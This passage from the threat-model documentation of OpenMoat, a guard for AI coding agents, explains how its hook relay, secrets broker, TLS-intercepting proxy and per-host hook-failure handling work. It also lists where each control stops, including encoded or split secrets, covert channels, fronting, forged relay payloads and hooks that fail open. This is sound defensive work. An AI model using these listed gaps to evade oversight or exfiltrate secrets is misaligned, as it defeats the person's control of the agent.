  `sandbox.proxy_serve_without_credential: true` (a lint warning) serves requests that
  carry none, as before ADR-044: any local process may then use the proxy, and a
  session escapes its taint by sending no credential.
- **The hook relay of `openmoat run` is attack surface (ADR-028).** Hooks inside the run's
  sandbox cannot open `~/.moat`, so they send each payload to the `openmoat run` process
  over the proxy's loopback port with the run's `MOAT_GUARD_TOKEN`, and that process
  decides with its own access. What it trusts and why:
  - *The token, for who may ask.* It is 256 bits, made per run and never written to
    disk, compared in constant time. A wrong one is recorded (`run-guard-token`) and
    gets no decision. As with the proxy credential, every process in the sandbox holds
    it and a same-user process that can read the agent's environment could take it.
    So the token does not tell the agent's hooks from any other code the sandbox runs:
    `kernel-self` denies the agent's shell the `openmoat guard` command line, but a
    script, a test runner or a package's install step can open the port and send a
    payload of its choosing. What that buys is bounded (ADR-070):
    - *Only the run's agent.* The service decides calls only for the host `openmoat run`
      started (for a program OpenMoat does not know, the host of the first call), and
      refuses any other with a deny and a `run-guard-host` row in the run's session.
    - *Only the run's sessions.* A session joins the run when the audit log has never
      seen it, or when the agent's own session start resumes one of its sessions.
      A session that ran outside the run, another agent's session, or any `run-…`
      session is refused (`run-guard-session`), and a run takes at most 64 sessions.
      So code in the sandbox cannot add rows to a session outside the run.
    - *No MCP tickets.* A relayed call leaves no ticket for `openmoat mcp proxy`. Inside
      the run no gateway can read the audit log to take one (ADR-049), so a ticket
      would only let a gateway outside the run pass a call no hook outside decided.
    - *No proxy credential.* A relayed session start issues none: the run's own applies.

    Within those bounds, code in the sandbox can still add rows to the run's own
    sessions with payloads it chose, each decided by the policy as if the agent had made
    the call. ADR-075 takes the token from tool commands where a host starts them apart
    from its hooks, and keeps a command from reading it out of its parent (`kern.procargs*`
    denied on macOS; no `/proc` grant, and a Landlock layer of the command's own, on Linux);
    the agents and children it does not reach are named there. It is not bound any more
    tightly than that on any OS (ADR-071 §4): a descriptor reaches hooks and commands alike,
    a script that runs `openmoat guard` itself is the same program with the same parent
    as a hook, and a per-run secret in the hook command would be readable by every
    process of the user in the sandbox. The run's link row for each agent session says
    that its rows show what was asked from inside the run, not that the agent asked it. It cannot choose the verdict of a row, change the lock or the policy, read
    a secret source, or make taint looser: link rows only add sessions to the run, and
    taint only tightens.
  - *Nothing in the payload beyond what `openmoat guard` already trusts.* The payload,
    host, Continue flag and working directory are the hook's input, parsed and decided
    as outside `openmoat run`; each field has a size limit checked before it is read.
  - *The endpoint, for the hook.* The sandboxed guard trusts the reply only from the
    address in its environment, which its host set, and only when the reply repeats
    the request's random nonce and carries exit 0 or 2. `openmoat run` holds the port for
    the whole run and the sandbox lets nothing bind one, so a command in it cannot
    take the port over. A command can point a guard it starts itself at a server of its
    own, which then answers that guard. That gains nothing: the command could skip the
    guard altogether, a forged answer leaves no audit row, and the hooks the host
    starts keep the host's environment.
  - *The sandbox, for the relay itself (ADR-070).* The two variables alone do not make a
    guard relay. A host that builds its hooks' environment from a file or setting
    OpenMoat does not guard could hand them to a hook outside any run, and a listener
    that repeats the nonce would answer every call. So the guard relays only when it
    cannot open its own lock and the refusal is the run's sandbox's: `EPERM` from
    Seatbelt on macOS, or, on Linux, a lock it cannot open while a seccomp filter holds
    the process (`Seccomp: 2`, which `openmoat run` always applies and no process can
    drop). Anywhere else it decides the call itself and records a `run-guard-outside`
    row beside it.
  - *The state directory, from the hook's command line (ADR-071).* `openmoat init`
    writes `--home <state directory>` into every hook it installs, and the lock pins
    the hook file. The guard decides with that directory whatever `MOAT_HOME` says,
    and denies a call whose `MOAT_HOME` names another one, so a hook environment
    cannot point it at another policy and lock, nor (on Linux, inside another seccomp
    sandbox such as a container's default profile) at a directory it cannot open to
    get the relay. Not covered: a hook written by a release before ADR-071, which has
    no `--home` and still reads `MOAT_HOME`; `openmoat status` and `openmoat doctor`
    report it as out of date until `openmoat init` rewrites it. The agent's own shell
    cannot set `MOAT_*` (`env-poison`), and the known hosts' settings files are under
    `kernel-self`.
  - Everything that goes wrong denies in the sandboxed guard, and the sandbox stays
    closed to `~/.moat` (tested in `tests/e2e/run_guard.rs`).
- **The secrets broker (ADR-020) keeps a value from the agent, nothing more.**
  `openmoat-proxy` holds the value of each `secrets:` entry. It refuses and records
  (`proxy-secret`) any request to another host whose head, or plain-HTTP body, carries
  the placeholder or the value. It defends against a prompt-injected agent that sends
  the token it holds to a host of the attacker's choosing, or through an allowed relay.
  The agent only ever holds the placeholder. It does not defend against:
  - an agent that reads the source itself (a file or variable no deny rule covers;
    `openmoat policy lint` warns);
  - the value encoded (base64, percent-encoding, compression) or split across requests,
    since the check matches exact bytes;
  - anything inside a CONNECT tunnel the proxy does not terminate (below), which is TLS
    and is not decrypted;
  - an observer on the network path of a plain-HTTP request to the owner host. The proxy
    injects the value there in clear text, but only for a secret that opts in with
    `plain_http: true`, which `openmoat policy lint` flags for any host off this machine;
  - covert channels such as timing, or data hidden in requests to the owner host;
  - before the proxy: `openmoat guard` denies a placeholder in a URL, web search or
    connecting command's arguments to another host (`placeholder-egress`), but not one
    in a file, a here-document, an environment variable or an encoded form;
  - an agent that asks the user to paste the secret into the conversation;
  - the owner host itself misusing the token. Its plain-HTTP answer to a request the
    value went into is searched for the value, as a terminated tunnel's answer is: the
    connection closes before the value reaches the agent, and a `proxy-secret` row says
    so. The request asks for `Accept-Encoding: identity` in place of the agent's
    codings, as in a terminated tunnel. That search reads the raw stream: a value the
    host sends compressed anyway, encoded or split by a chunked body's framing is not
    recognised there (the terminated path reads the framing and refuses an answer with
    a content coding), and later requests on the same connection carry no value, so
    their answers are not searched;
  - traffic that does not go through `openmoat proxy`: the agent's own requests and
    in-process tools; every host sandbox command unless the policy sets
    `sandbox.proxy_port`; and even then, under Codex, every command whose Codex was
    started without `HTTP(S)_PROXY` naming it (ARCHITECTURE.md §13).
- **TLS termination (ADR-043) puts the value into HTTPS, inside `openmoat run`, and
  for Claude Code sessions under `sandbox.proxy_tls_sessions` (ADR-141 §4).**
  For a secret that says `tls: terminate`, the run's proxy decrypts the agent's tunnel to
  the host with a leaf its own CA signs, checks each request and adds the value outside
  the sandbox. With `sandbox.proxy_tls_sessions: true` in the person's own policy, the
  standalone `openmoat proxy` does the same for a Claude Code session whose
  `SessionStart` hook gave it the CA's certificate (a credential with the trust mark,
  signed, so a session cannot add it); every other session's tunnel is relayed with the
  placeholder. A repository policy or pack that sets it does not load. What it widens: the
  session's TLS clients trust OpenMoat's CA for the hosts its name constraints permit;
  the key stays in `~/.moat/proxy-ca/`, which `kernel-self` denies. What it defends
  against:
  - *The agent reading the value back.* The answer is searched for every brokered value
    and stopped before one, raw and without its chunked framing; `Accept-Encoding` is
    forced to `identity` and an answer with any other content coding is refused.
  - *A token used for more than it is for.* With `allow` rules, a request they do not
    name never reaches the host: other methods and paths, a path the server could read
    as another (`..`, `%2e%2e`, `%2f`, `..;`, double encoding, `//`, `\`), method
    override headers and `_method`.
  - *Another host through the same tunnel.* The SNI must name the CONNECT host; inside,
    the target must be a path and `Host` must name the tunnel's host and port; one
    request per tunnel, so connection reuse cannot switch host after the check; HTTP/2
    is refused in the handshake. The proxy never follows a redirect; a client that does
    reaches the other host through a new CONNECT, decided and leak-checked as any.
  - *A forged upstream.* The proxy verifies the host's certificate against the system's
    roots with the CONNECT host as the name, before any byte of the request is sent.
  - *The CA's key.* `openmoat proxy ca init` is person-only (`kernel-self` denies an
    agent's run of it, also under the pseudo-terminal wrappers); the key is readable by the person's account alone in
    `~/.moat/proxy-ca/`, which `kernel-self` denies reading and no sandbox OpenMoat writes
    grants (Seatbelt, Landlock and bubblewrap in `openmoat run`; Claude Code's
    `denyRead`; Codex and Cursor grant named paths only). `openmoat run` refuses to start
    with a key others may read or a folder others may write, and `doctor` names it.
    Both files are pinned in the
    lock; a changed one is drift. The CA's name constraints limit it to the terminated
    hosts, so even a leaked key cannot sign for any other name, and nothing outside a run
    trusts it.

  What it does not defend against:
  - a value the host sends back encoded (base64, JSON escapes, inside an image), or only
    part of it;
  - data the agent puts in a request the rules allow (an allowed `POST` still carries a
    body), the host itself reflecting the token, or a host that answers a method or path
    other than the one its request line names (a framework reading a method from a form
    body, which the proxy does not parse);
  - a name under a terminated host: the CA's DNS constraint covers `*.host` too, as RFC
    5280 defines it, though the proxy terminates only the host itself;
  - clients that ignore the CA variables or pin certificates: they cannot use the host
    (the safe failure), and the files and variables are not a boundary, since a command
    in the run can only change what it itself trusts;
  - while the run lasts, plaintext of terminated requests and answers in the proxy's
    memory (outside the sandbox).
- **The standalone proxy's TLS interception is attack surface (ADR-043, ADR-062,
  ADR-141 §4, ADR-150).** With a proxy CA, `openmoat proxy` decrypts the tunnels of
  Claude Code sessions to `requests:` hosts, and with `sandbox.proxy_tls_sessions` to
  the hosts of `tls: terminate` secrets. Three parts can be attacked, each with its
  limit:
  - *The CA's key.* Whoever holds it can sign a certificate that every session given
    the trust files accepts for the CA's hosts. It is made by `openmoat proxy ca init`
    alone (person-only), written owner-only (0600) in `~/.moat/proxy-ca/`, refused when
    others may read it or replace its folder, and pinned in the policy lock. No sandbox
    OpenMoat writes lets a command read it: tests check Seatbelt's profile, Claude Code's
    `denyRead`, Landlock's grants and the Isolated tier's mounts (the `proxy_keys` tests
    in `crates/openmoat-cli/src/sandbox/`), and `kernel-self` denies it to the agent's
    own tools. A session gets the certificate, never the key. The CA's name constraints
    limit it to the hosts it was made for, with no IP address, so a stolen key signs
    for nothing else. Leaf certificates are made in memory per host, never written, and
    valid for three days at most. Rotation is `openmoat proxy ca init` again, then a
    restart of the proxy ([USAGE.md](USAGE.md)); a session started before it trusts the
    old certificate, whose key is gone, until it starts again. Limits: a process of the
    person's own account outside every sandbox can read the key, as it can every file
    of that account; and the CA lasts a year unless rotated.
  - *TLS and HTTP parsing.* The agent's side of a decrypted tunnel and the host's
    answer are parsed by the proxy, outside the sandbox. TLS is rustls (HTTP/1.1 only,
    HTTP/2 refused in the handshake); HTTP is `httparse` and the proxy's own body and
    answer readers. The `proxy_parse` fuzz target covers the request head and the
    `ClientHello` before a tunnel; `tunnel_exchange` covers the exchange inside one: the
    head and its `Host` against the CONNECT host, the leak check, the request and
    `allow` rules, chunked and sized bodies, one request per tunnel, and the answer's
    search for brokered values, and asserts that no second request, no other host's
    secret and no brokered value in an answer gets through. Limits: rustls's own
    parsing is not fuzzed here (rustls fuzzes it upstream), and a parser bug the fuzzers
    have not found runs with the proxy's rights: the secrets' values and the CA's key
    are in its memory.
  - *Credential inheritance.* Which session a tunnel belongs to, and whether it may be
    decrypted, comes from the session's proxy credential, which every process of the
    session inherits (the item "A proxy credential is shared by everything in its
    session" above). The trust mark is signed, so a session issued without the trust
    files is never decrypted and cannot claim to be one
    (`crates/openmoat-cli/src/proxy_session/tests.rs`,
    `crates/openmoat-proxy/src/session/tests.rs`). Limits: a process that holds a
    session's credential sends as that session, under its taint and rules, until the
    credential expires or the session ends.
- **By default the host sandboxes' own proxies decide network.** The default is no
  `sandbox.proxy_port`. Claude Code's and Codex's proxies then enforce the policy's
  domain names, with no direct route out. They do not write OpenMoat's audit log and
  decide only by domain name; only Claude Code's injects brokered secrets (next item),
  Codex's does not. Claude Code still refuses local addresses through its own check;
  Codex refuses link-local and private ones.
- **Claude Code's mask mode is Claude Code's broker, not OpenMoat's.** For each
  `secrets:` entry with an `env` or `file` source whose host is in `net` allow,
  `openmoat sandbox sync` writes a `sandbox.credentials` `mask` entry limited to that host
  and turns on `network.tlsTerminate`, which Claude Code needs for masking and calls
  experimental ([sandboxing](https://code.claude.com/docs/en/sandboxing#mask-credentials)).
  Sandboxed commands then hold a placeholder and Claude Code's proxy, which now
  terminates their TLS, sends the value to that host. OpenMoat does not see or record
  those requests, and Claude Code's proxy adds no content filtering. A `keychain` or
  `command` source, a host outside `net` allow, and a `plain_http` secret (which goes to one port
  only, while Claude Code's broker would inject it on every port) are not masked; they keep the hook's and `openmoat proxy`'s handling. On macOS a `file`
  source is denied, not masked. `openmoat doctor` reports each secret's state and flags a
  hand-set `credentials.allowPlaintextInject`.
- **With `sandbox.proxy_port`, host sandbox network depends on a running `openmoat proxy`.**
  - Claude Code's sandboxed commands reach the network only through it. While it is
    stopped they have none, and `openmoat doctor` and `openmoat status` warn; nothing falls
    back to direct network.
  - Programs that speak only SOCKS5 have no network at all.
  - Codex's proxy hands what it allows to `openmoat proxy` only when Codex runs with
    `HTTP(S)_PROXY` naming it, which `config.toml` cannot set.
  - Codex's own API requests then go through `openmoat proxy` too. Its API hosts
    (`api.openai.com`, `chatgpt.com`) need a `fetch` allow rule, or Codex cannot reach
    its model.
- **An allowed host can front for another site on the same provider.** `openmoat proxy`
  checks the cleartext TLS server name against the CONNECT host and refuses an
  encrypted one (ECH, unless `sandbox.proxy_allow_ech`), but it does not see the HTTP
  `Host` header inside the tunnel, which some CDNs still route by.
- **Connections refused at accept are counted, not listed.** A `503` before the
  request is read has no host to record; `openmoat proxy` writes one `proxy-capacity`
  row at once and then one per 10 seconds with the count, written when the next
  connection arrives after that time, so the count of a burst's end can be missing
  until then.
- **Refusals before a credential is verified are counted, not listed (ADR-070).** Any
  local process can send the proxy requests with no or a wrong credential (`407`,
  `proxy-session`) or a head it cannot read (`400`, `proxy-request`), and the hook relay
  of `openmoat run` calls with a wrong token (`run-guard-token`). A row for each would
  let that process grow the audit log without limit, and a log that can no longer be
  written makes the proxy and the guard refuse everything. So the first of each kind
  is recorded as it was, and the ones in the 10 seconds after it are counted in the
  next row of the kind, which keeps the last one's reason. The rows of a flood are
  bounded by time, not by the number of requests. Every request is still refused;
  only the requests a later row counts have no row with their destination of their
  own. The count of the last interval before the proxy or the run stops can be
  missing.
- **A miswired command can skip the guard.** Codex 0.160.1–0.166.0 ignores `args`
  in command hooks. OpenMoat writes the guard arguments in `command` and supplies
  `commandWindows`; `init`, `policy upgrade` and `sandbox sync` repair legacy entries.
  Bare `openmoat` denies hook JSON on non-terminal stdin with exit 2 and stderr.
  This does not protect a missing binary or an untrusted hook: Codex skips those.
  `status` and `doctor` reject the legacy shape but only warn about the user's
  stored trust hash: the advisory hash mirror never gates calls or commands;
  the person must trust the new OpenMoat hook in Codex's `/hooks` screen.
- **When the hook fails, most hosts run the call.** The host rows below come from
  each host's documentation or source as of 2026-10-07 ([Claude Code hooks][cc-hooks],
  [Codex hooks][codex-hooks] and [`pre_tool_use.rs`][codex-pre],
  [`command_runner.rs`][codex-runner], [Cursor hooks][cursor-hooks], the OpenClaw
  [hook reference][openclaw-hooks] (2026.10.5) and OpenMoat's own OpenClaw plugin
  (`crates/openmoat-hosts/src/host/openclaw/integration/openmoat.mjs`), Continue
  [`hookRunner.ts`][cn-runner], and for Gemini CLI its [hooks reference][gemini-hooks]
  and `packages/core/src/hooks/hookRunner.ts` of `@google/gemini-cli` 0.65.0, checked
  2026-10-20, and for Hermes Agent [`agent/shell_hooks.py`][hermes-hooks] and
  `hermes_cli/plugins.py` of v0.22.5, checked 2026-10-25, for the Cline CLI
  `sdk/packages/core/src/hooks/hook-file-hooks.ts` and `subprocess-runner.ts` of
  `cline/cline` `cli-v3.0.74`, checked 2026-11-03, and for goose
  `crates/goose/src/hooks/mod.rs` of `aaif-goose/goose` v1.57.0, checked 2026-11-03); *unverified* marks what the source does not state,
  and the OpenClaw column is *unverified* against a running Gateway. The Antigravity CLI column comes from its documentation, which leaves all of these cases open, and from the weekly real-agent run of 2026-11-12 ([43254846914][agy-run]), which saw a real `agy` on Linux and macOS block the call when the hook binary was missing and when it exited 1 without output; the other cases are *unverified*. The Qwen Code column comes from its [hooks page][qwen-hooks] and `packages/core/src/hooks/hookRunner.ts` and `core/toolHookTriggers.ts` of `QwenLM/qwen-code` `main`, checked 2026-11-14, and is *unverified* against a running `qwen`. The Crush column comes from `docs/hooks/README.md` and `internal/hooks/runner.go` of `charmbracelet/crush` `main` (v0.101.0), checked 2026-11-14, and is *unverified* against a running `crush`. OpenClaw has no
  command hook: its "hook" is OpenMoat's plugin, which runs `openmoat guard` and turns the
  outcome into OpenClaw's answer. The rows marked "ours" are tested end to end with
  the real binary (`crates/openmoat-cli/tests/e2e/host_failures.rs`), and
  each host's `HostSpec` (`on_hook_failure`, and `gaps` for its `known gaps` line, in
  `crates/openmoat-hosts/src/host/<id>.rs`) repeats the host rows.

  | Case | Claude Code | Codex | Cursor | OpenClaw | Gemini CLI | Hermes Agent | Cline CLI | goose | Antigravity CLI | Continue CLI | Qwen Code | Crush |
  |---|---|---|---|---|---|---|---|---| --- |---|---|---|
  | Hook binary missing or cannot start | 2.1.295 and later: blocks, `openmoat init` sets `onFailure: "block"` on `PreToolUse`; before: runs the call | runs the call | blocks: `openmoat init` sets `failClosed` (*unverified* for a missing binary; Cursor runs a shell string, which exits 127) | blocks: the plugin blocks when `openmoat` is missing or cannot start | blocks: bash exits 127 with a message; on Windows the entry exits 2 when PowerShell cannot run `openmoat` (*unverified*) | blocks: `openmoat init` sets `fail_closed: true`, and a command that cannot start fails closed | blocks: OpenMoat's script prints a `cancel` when `openmoat` cannot start; runs the call when the script itself cannot start (no `sh`, as on native Windows) | blocks: `openmoat init` sets `on_failure: block`; goose runs the hook with `sh -c`, so a missing `openmoat` exits 127 | blocks: seen in the weekly real-agent run on Linux and macOS (not documented) | runs the call | runs the call: a hook that cannot start is a non-blocking error (Qwen Code has no fail-closed setting) | runs the call: a non-blocking error (Crush has no fail-closed setting) |
  | Hook crashes or exits non-zero, not 2, without output | 2.1.295 and later: blocks (`onFailure`); before: runs the call | runs the call | blocks (`failClosed`) | blocks (the plugin); a plugin handler that throws is blocked by OpenClaw | runs the call; with output, any exit but 0 and 1 blocks, and a killed hook counts as exit 0 | blocks (`fail_closed`: a non-zero exit with no decision) | blocks: the script prints a `cancel` unless `guard` exits 0, or 2 with a reply (Cline never reads the exit code) | blocks (`on_failure: block`: a non-zero exit without a block) | blocks: seen with a hook that exits 1 without output, in the weekly real-agent run on Linux and macOS (not documented) | runs the call | runs the call (a non-blocking error); a decision in JSON on stdout is read whatever the exit code | runs the call for any code but 0, 2 and 49 (a logged, non-blocking error); a JSON object on stdout is applied whatever the code |
  | Hook times out | 2.1.295 and later: blocks (`onFailure`); before: runs the call | runs the call | blocks (`failClosed`) | blocks: the plugin after 45 s without an answer, OpenClaw when the handler outlasts its timeout | runs the call: Gemini CLI has no fail-closed setting | blocks (`fail_closed`); so does `plugins.hook_callback_timeout` (30 s by default) running out | runs the call: Cline kills the script after 120 s and has no fail-closed setting | blocks (`on_failure: block`) | not documented (*unverified*): assumed to run the call | runs the call (a killed hook counts as exit 0) | runs the call (SIGTERM, then SIGKILL after 2 s) | runs the call ("no opinion") |
  | Timeout: host default / set by `openmoat init` | 600 s / 600 s (`ConfigChange` 60 s) | 600 s / 600 s | not documented (*unverified*) / 600 s | 15 s / 60 s (`plugins.entries.openmoat.hooks.timeouts.before_tool_call`; OpenClaw accepts up to 600 s) | 60 s / 600 s (in milliseconds in `settings.json`) | 60 s / 60 s (Hermes clamps a longer one to 300 s; `plugins.hook_callback_timeout` bounds it too) | 120 s / 120 s (Cline's own, not settable) | 30 s / 60 s | 30 s / 600 s | 600 s / 600 s (Claude Code's entry) | 60 s / 600 s (a value of 1000 or more is read as milliseconds) | 30 s / 600 s |
  | Hook prints no or malformed JSON, exit 0 | runs the call | runs the call | blocks (permission hooks) | no output: no decision (a `defer`), OpenClaw's own checks decide; malformed: blocks (the plugin) | no output: no decision (a `defer`), Gemini CLI's own policy decides; malformed: runs the call, the text shown as a message | no output or `{}`: no decision (a `defer`), Hermes's own checks decide; not a JSON object: blocks (`fail_closed`) | no output or `{}`: no decision (a `defer`), Cline's own approval decides; not JSON: runs the call | no output: no decision (a `defer`), goose's own approval, asked before the hook, stands; malformed: blocks (`on_failure: block`) | not documented (*unverified*): OpenMoat always prints a `decision` | runs the call | no output: no decision (a `defer`), Qwen Code's own permission flow decides; plain text: an allow; malformed JSON: runs the call | no output: no decision (a `defer`), Crush's own permission flow decides, which `--yolo` skips; malformed: runs the call |
  | Exit 2 | blocks | blocks when stderr is not empty | blocks | blocks (the plugin; with or without a readable deny) | blocks when it prints something (stdout, else stderr, is the reason); silent, runs the call | blocks (the reason from a `block` on stdout, else stderr) | not read: only a `cancel` on stdout blocks, which the script passes on from `guard` | blocks (the reason from stderr; a `block` on stdout blocks whatever the exit code) | not documented (*unverified*); the plugin guide says a non-zero exit is ignored, so OpenMoat blocks with `deny` on stdout and exit 0 (ADR-100) | blocks | blocks (stderr is the reason; stdout is not read) | blocks (stderr, else a JSON `reason`, is the reason); 49 also halts the turn |
  | Ours: malformed or truncated payload, unknown event | deny, exit 2 | deny, exit 2 | deny, exit 2 | deny, exit 2 | deny, exit 2 | deny, exit 2 | deny (`cancel`) | deny, exit 2 | deny on stdout, exit 0 | deny, exit 2 | deny, exit 2 | deny, exit 2 |
  | Ours: tool OpenMoat does not know | defer (no output: Claude Code's own prompt and rules decide), rule `ungoverned`, recorded | as Claude Code | a tool naming a path is checked as writing it (reading it only for Cursor's listing and search tools); otherwise `tool.unknown` with whatever else its arguments name (paths and URLs by their look, commands), which needs review (sent as a deny) | every tool reaches the plugin; one OpenMoat does not know is `tool.unknown` together with the paths, URLs and commands its arguments name (POLICY.md §6), which defers when they name nothing denied | every tool reaches the hook (matcher `*`); one OpenMoat does not know is `tool.unknown` with what its arguments name, as OpenClaw's; its to-do, tracker, plan, skill and subagent tools are `ungoverned` | every tool reaches the hook (no matcher); one OpenMoat does not know is `tool.unknown` with what its arguments name, as OpenClaw's; its to-do, clarify, session-search, skill-list and subagent tools are `ungoverned` | every tool reaches the hook; one OpenMoat does not know is `tool.unknown` with what its arguments name, as OpenClaw's, and a `<server>__<tool>` one the MCP tool `mcp__<server>__<tool>`; `ask_question` and `submit_and_exit` are `ungoverned` | every tool reaches the hook (no matcher); one OpenMoat does not know is `tool.unknown` with what its arguments name, as OpenClaw's; Code Mode's `list_functions` and `get_function_details` are `ungoverned` | checked for the paths, URLs and commands its arguments name; `tool.unknown` decides the tool itself (a `defer` is answered as `allow`, which leaves it to the host's own policy) | as Claude Code | every tool reaches the hook (matcher `*`); one OpenMoat does not know is `tool.unknown` with what its arguments name, as OpenClaw's; its to-do, question, plan-mode and tool-search tools are `ungoverned` | every tool reaches the hook (no matcher); one OpenMoat does not know is `tool.unknown` with what its arguments name, as OpenClaw's, an `mcp_<server>_<tool>` one the MCP tool of that name; a subagent start needs review (sent as a deny); its to-do, question, job and log tools are `ungoverned` |
  | Ours: no decision by the guard's deadline (30 s, `GUARD_BUDGET_S`, or the host's shortest limit less 5 s: 25 s for Hermes Agent; ADR-120) | deny in the payload's event's format, exit 2, written once by a watchdog thread whatever the decision is stuck on; listed in `~/.moat/guard-hangs.log`, and in the audit log as `hook-deadline` where it can still be written | same | same | same | same | same, at 25 s | same | same | deny on stdout, exit 0 | same | same | same |
  | Ours: the guard cannot answer at all before the host's limit (stopped, or killed with the hook command) | the host's "Hook times out" row | same | same | same | same | same | same | same | same | same | same | same |
  | Ours: hook missing, out of date or naming a binary that does not exist | `openmoat status` and `openmoat doctor`: `not protected` | same | same, and an entry without `failClosed: true` | same (the plugin file and its `openclaw.json` entries); a plugin that has not reported loading since it was written or OpenClaw changed is a note (ADR-042) | same | same, and a hook its `shell-hooks-allowlist.json` does not approve or an entry without `fail_closed: true` | same (the script, which OpenMoat owns whole) | same, and an entry without `on_failure: block` (stale) | same, and an entry with `enabled` not `true` | not applicable: `cn` fires no hooks (below) | same, and `disableAllHooks` in its settings | same |

  With OpenMoat's hook entry as `openmoat init` writes it (the fail-closed flags above,
  and the hook command's own exit 2 where the guard could not run, ADR-109), each agent
  has one state, derived from its `HostSpec::hook_failure` (`HookFailure::state`):
  **fails closed**; **fails open**: the Cline CLI (its hook script cannot start on native
  Windows, and Cline has no setting that blocks a failed hook) and the Continue CLI (it
  runs no hooks); or **fails closed from a version**: Claude Code from 2.1.295, with
  `onFailure: "block"` on OpenMoat's entry, and open before. The generated table in
  [LIMITS.md](LIMITS.md#if-the-hook-fails) lists every agent's state. A hook that fails
  open is a gap only when the hook fails, but nothing then checks the call. Two ways close
  it: an agent version that blocks (update it, then run `openmoat init`, which writes the
  flag), or `openmoat run`, whose OS sandbox holds whether or not the hook answers. With
  `sandbox.strict: true` in the person's policy, `openmoat guard` denies every call of an
  agent whose hook fails open with `hook-fails-open`, outside `openmoat run`: for Claude
  Code, unless every copy found on `PATH` and in an editor extension reports 2.1.295 or
  later and OpenMoat's entry carries the flag; a version that cannot be read is a refusal
  (ADR-149). `openmoat doctor` names each such agent with its fix, and `doctor --verbose`
  lists every agent's state.

  What `openmoat status` and `openmoat doctor` print as each host's `known gaps`, and what the
  host does when its hook fails, generated from its `HostSpec` (`gaps`,
  `on_hook_failure`; `OPENMOAT_TEST_UPDATE_DOCS=1 cargo test -p openmoat-hosts --test
  docs`); do not edit the list:

  <!-- generated:hosts-gaps -->
  - **Claude Code.** Known gaps: file tools, WebFetch and MCP servers run outside the OS sandbox; before Claude Code 2.1.295 calls run unchecked if the hook binary is missing or crashes. When the hook fails: before 2.1.295 runs the call when the hook is missing, cannot start, exits non-zero other than 2, or times out (default 600 s); from 2.1.295 blocks it (`openmoat init` sets `onFailure: "block"`); on Windows without Git for Windows or Git Bash, before 2.1.310 a hook's block, its exit 2 included, can still let the call through.
  - **Codex.** Known gaps: web search, hosted tools, code mode's `exec`/`wait` and `request_permissions` are not hooked; what `write_stdin` types into a running command is not hooked, so a command that starts a shell, REPL, editor or login without its own commands needs review; reviews become denies; Codex skips a new or changed hook until the person trusts it in `/hooks`, and `[features] hooks = false` turns hooks off (`openmoat status` and `doctor` report that); a call runs unchecked if the guard cannot answer at all before the hook's time limit (stopped, or killed with the hook command). When the hook fails: blocks the call when `openmoat` is missing, cannot start or is killed (the hook command exits 2 with a reason itself then); a slow hook is denied by the guard itself after 30 s, before the 600 s limit `openmoat init` writes (ADR-120); runs the call only when the guard cannot answer at all before that limit (stopped, or killed with the hook command).
  - **Cursor.** Known gaps: commands Cursor runs outside its sandbox (a rerun or call its Auto-review classifier approves, Run Everything mode, the CLI without `--sandbox enabled`) are not confined; file-tool reviews become denies; Task and tools that name no path are not hooked; a failed hook blocks the call. When the hook fails: runs the call when the hook is missing, crashes or times out, unless the hook entry sets `failClosed: true`; then it blocks the call.
  - **OpenClaw.** Known gaps: no OS sandbox from OpenMoat; parameters another plugin changes are undone, except where that plugin also asks for approval (OpenClaw then keeps the parameters the person approved) or runs after OpenMoat's last handler, at the same lowest priority or a lower one (`-Infinity`); OpenClaw's process input is not checked; calls run unchecked if the Gateway does not load the plugin (`openmoat status` and `doctor` say when it has not reported loading since it or OpenClaw changed); a failed or slow hook blocks the call. When the hook fails: blocks the call when OpenMoat's plugin throws or times out (OpenClaw's `before_tool_call` fails closed), and the plugin blocks when `openmoat` is missing, crashes or does not answer; runs the call unchecked when the Gateway does not load the plugin (a load error leaves the plugin `status: "error"` and the Gateway running).
  - **GitHub Copilot CLI.** Known gaps: a hook that cannot answer at all before its time limit (its process stopped) lets the call run; `disableAllHooks` in Copilot's user or a repository's `settings.json` turns the hook off (`openmoat status` and `doctor` report it); MCP tools are told apart from built-in ones only by name, so a changed server is traced by its `<server>-` prefix; reviews become denies in autopilot; no OS sandbox is configured. When the hook fails: blocks the call when the hook cannot start, crashes or exits non-zero; a slow hook is denied by the guard itself after 30 s, before the `timeoutSec` of 600 s `openmoat init` writes (ADR-120); runs the call when the guard cannot answer at all before that limit (stopped, or killed with the hook command) or the hook's file is gone.
  - **pi.** Known gaps: no OS sandbox from OpenMoat; pi has no approval step of its own, so a call OpenMoat defers runs; an input change by an extension pi loads after OpenMoat's (a package's) and an extension that replaces a built-in tool are not checked; a trusted project's `.pi` settings and extensions load with the agent's rights; calls run unchecked if pi does not load the extension (`openmoat status` and `doctor` report a settings entry that turns it off, and a session pi wrote since the extension or pi changed without the extension reporting that it loaded); a failed or slow hook blocks the call. When the hook fails: blocks the call when OpenMoat's extension throws (pi's `tool_call` fails closed), and the extension blocks when `openmoat` is missing, crashes or does not answer within 45 s; runs the call unchecked when pi does not load the extension (`--no-extensions`, or an `extensions` entry in pi's or a trusted project's settings that turns it off).
  - **Gemini CLI.** Known gaps: no OS sandbox from OpenMoat; in a folder Gemini CLI does not trust it runs no settings hooks at all and asks the person before every tool instead; a project's `.gemini/settings.json` can turn hooks off or add a hook that rewrites a call's arguments (`openmoat status` and `doctor` warn about one); extension hooks run beside OpenMoat's; a search without a `dir_path` is checked over the working directory and the `context.includeDirectories` of the user and project settings, not over directories added with `--include-directories` or `/directory add`; a hook that cannot answer at all before its time limit (its process stopped) lets the call run. When the hook fails: blocks the call when `openmoat` is missing or killed, which the hook command turns into exit 2 with a reason (ADR-109); a slow hook is denied by the guard itself after 30 s, before the 600 s limit `openmoat init` writes (ADR-120); runs the call only when the guard cannot answer at all before that limit (stopped, or killed with the hook command): Gemini CLI has no fail-closed setting.
